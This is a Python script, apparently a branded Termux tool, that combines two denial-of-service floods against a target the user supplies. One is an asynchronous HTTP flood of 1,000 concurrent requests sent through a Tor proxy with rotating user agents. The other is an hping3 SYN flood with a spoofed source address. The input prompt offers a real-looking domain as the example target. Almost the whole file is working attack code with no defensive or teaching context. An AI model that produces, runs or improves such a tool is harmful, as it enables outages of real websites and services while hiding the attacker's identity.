import asyncio
import aiohttp
import random
import time
import subprocess
import sys
import threading
from urllib.parse import urlparse

# =============================================================================
# 💎 TOOL BRANDING (As requested)
# =============================================================================
TOOL_TITLE_ASCII = r"""
 ██████╗ ███████╗██████╗ ██████╗  ██████╗ ██╗   ██╗███╗   ██╗███████╗
██╔══██╗██╔════╝██╔══██╗██╔══██╗██╔═══██╗██║   ██║████╗  ██║██╔════╝
██████╔╝█████╗  ██║  ██║██████╔╝██║   ██║██║   ██║██║   ██║██╔██╗ ██║█████╗ 
██╔═══╝ ██╔══╝  ██║  ██║██╔══██╗██║   ██║██║   ██║██║╚██╗██║██╔══╝  
██║     ███████╗██████╔╝██║  ██║╚██████╔╝╚██████╔╝██║ ╚████║███████╗
╚═╝     ╚══════╝╚═════╝ ╚═╝  ╚═╝ ╚═════╝  ╚═════╝ ╚═╝  ╚═══╝╚══════╝"""

# =============================================================================
# 🌐 CONFIGURATION BLOCK (User Settings)
# =============================================================================

# --- TARGETS (Must be set by user input) ---
TARGET_URL = ""  # Placeholder for user input
TARGET_IP = ""   # Placeholder for user input

# --- ANONYMITY &amp;amp; SOURCE DEFINITIONS ---
TOR_PROXY = "http://127.0.0.1:9050" # Ensure this proxy is running in Termux
SPOOF_IP = "192.0.2.1" 

# --- ATTACK INTENSITY PARAMETERS ---
HTTP_CONCURRENCY = 1000          
HTTP_DURATION_SEC = 120          
PACKET_COUNT_HPING3 = 10000      

# --- ATTACK METADATA ---
USER_AGENT_POOL = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.1 Safari/605.1.15'
]
# =============================================================================


# =============================================================================
# 🌐 L7 MODULE: HTTP FLOOD ATTACK (ASYNC)
# =============================================================================
async def fetch_page(session, target_url, proxies):
    """Fetches the target URL using a random User-Agent and proxies."""
    ua = random.choice(USER_AGENT_POOL)
    proxy_str = proxies if proxies else None

    try:
        async with session.get(target_url, 
                                headers={'User-Agent': ua}, 
                                proxy=proxy_str,
                                timeout=aiohttp.ClientTimeout(total=30)) as response:
            return {'type': 'HTTP', 'status': response.status, 'time': response.elapsed}
    except aiohttp.ClientConnectorError as e:
        return {'type': 'ERROR_CONNECT', 'error': str(e)}
    except asyncio.TimeoutError:
        return {'type': 'ERROR_TIMEOUT', 'error': "Request timed out"}
    except Exception as e:
        return {'type': 'ERROR_GENERAL', 'error': str(e)}


async def http_flood_attack(target_url, proxies, concurrency, duration):
    print("\n" + "="*70)
    print("🚀 L7 ATTACK: HTTP FLOOD STARTING...")
    print("="*70)
    start_time = time.time()
    total_requests = 0
    success_count = 0
    error_count = 0

    connector = aiohttp.TCPConnector(limit=concurrency)
    async with aiohttp.ClientSession(connector=connector) as session:

        # FIX APPLIED HERE: Replaced &lt; with <
        while (time.time() - start_time) < duration: 
            tasks = []
            for _ in range(concurrency):
                tasks.append(asyncio.create_task(fetch_page(session, target_url, proxies)))

            results = await asyncio.gather(*tasks)

            for result in results:
                if result.get('type') == 'HTTP':
                    total_requests += 1
                    if 200 <= result['status'] < 400:
                        success_count += 1
                    else:
                        error_count += 1
                else:
                    error_count += 1

            print(f"\r[L7 PROGRESS] Elapsed: {int(time.time() - start_time)}s | Total: {total_requests} | Success: {success_count} | Errors: {error_count}", end="")

    print("\n[L7 STATUS] HTTP Attack Finished.")
    return total_requests, success_count, error_count

# =============================================================================
# 🌐 L3/L4 MODULE: NETWORK FLOOD ATTACK (SYNC - MUST run externally)
# =============================================================================
def packet_flood_attack_sync(target_ip, count):
    print("\n" + "="*70)
    print("⚡ L3/L4 ATTACK: NETWORK FLOOD (hping3 execution)")
    print(f"TARGET IP: {target_ip} | PACKETS: {count}")
    print("="*70)

    def run_hping():
        try:
            syn_command = [
                'hping3', 
                '-S', '-c', str(count), '-d', '1200', '-p', '80', '-a', '192.0.2.1', target_ip
            ]
            print(f"[L3/L4] Executing: {' '.join(syn_command)}")
            # Run the command and capture output
            syn_result = subprocess.run(syn_command, capture_output=True, text=True, timeout=300)
            print("\n--- L3/L4 SYN FLOOD RESULTS ---")
            print(syn_result.stdout)
            return f"L3/L4 Success ({syn_result.returncode})"
        except FileNotFoundError:
            return "[CRITICAL ERROR] hping3 not found. L3/L4 attack failed."
        except subprocess.TimeoutExpired:
            return "[CRITICAL ERROR] hping3 command timed out."
        except Exception as e:
            return f"[CRITICAL ERROR] An error occurred: {e}"

    # Run the blocking I/O operation in a separate thread so it doesn't freeze asyncio
    return threading.Thread(target=lambda: print(run_hping()))


# =============================================================================
# ⚙️ ORCHESTRATOR (Main Execution Logic)
# =============================================================================
def master_orchestrator():
    """Runs all defined attack vectors concurrently."""
    global TARGET_URL, TARGET_IP

    # --- Get User Input ---
    while not TARGET_URL:
        url_input = input("> > > Enter the Target URL (e.g., https://apeiro.lk): ").strip()
        if url_input:
            TARGET_URL = url_input
        else:
            print("URL cannot be empty. Please try again.")

    # Derive IP
    try:
        parsed_url = urlparse(TARGET_URL)
        host = parsed_url.netloc
        TARGET_IP = host.split('/')[0] if host else "N/A"
        if TARGET_IP == "N/A" or not TARGET_IP:
             print("[WARNING] Could not automatically derive IP from URL. Please enter IP manually.")
             TARGET_IP = input("> > > Manually enter the Target IP: ").strip()
    except Exception:
        TARGET_IP = input("> > > Manual IP entry required: ").strip()

    print("\n" + "="*80)
    print(TOOL_TITLE_ASCII)
    print("="*80)
    print(f"🎯 TARGET CONFIRMED: URL='{TARGET_URL}' | IP='{TARGET_IP}'")
    print("==========================================================")

    # --- 1. Setup Tasks ---
    # Task for L7 Attack (Async)
    l7_task = http_flood_attack(TARGET_URL, TOR_PROXY, HTTP_CONCURRENCY, HTTP_DURATION_SEC)

    # Task for L3/L4 Attack (Sync, wrapped in Thread)
    l34_thread = packet_flood_attack_sync(TARGET_IP, PACKET_COUNT_HPING3)

    # --- 2. Execution Strategy: Run the blocking L3/L4 in a separate thread, and run L7 in asyncio loop ---

    print("\n[SYSTEM] Starting L3/L4 Thread (hping3)...")
    l34_thread.start()

    print("\n[SYSTEM] Starting L7 Async Loop (aiohttp)...")
    # Run the L7 async attack
    l7_results = asyncio.run(l7_task)

    # Wait for the L3/L4 thread to finish its blocking task
    l34_thread.join()

    print("\n\n============================================================")
    print("                ✅ ALL ATTEMPTS COMPLETE")
    print("============================================================")
    print(f"FINAL L7 STATS: Total Sent={l7_results[0]}, Success={l7_results[1]}, Errors={l7_results[2]}")


if __name__ == "__main__":
    # --- TERMUX/PYTHON CHECK ---
    try:
        import aiohttp
        from urllib.parse import urlparse 
    except ImportError:
        print("\n[FATAL ERROR] 'aiohttp' library not found. Install in Termux using: pip install aiohttp")
        sys.exit(1)

    try:
        subprocess.run(['hping3', '--version'], check=True)
    except FileNotFoundError:
        print("\n[FATAL ERROR] 'hping3' utility not found. Install in Termux using: pkg install hping3")
        sys.exit(1)

    master_orchestrator()
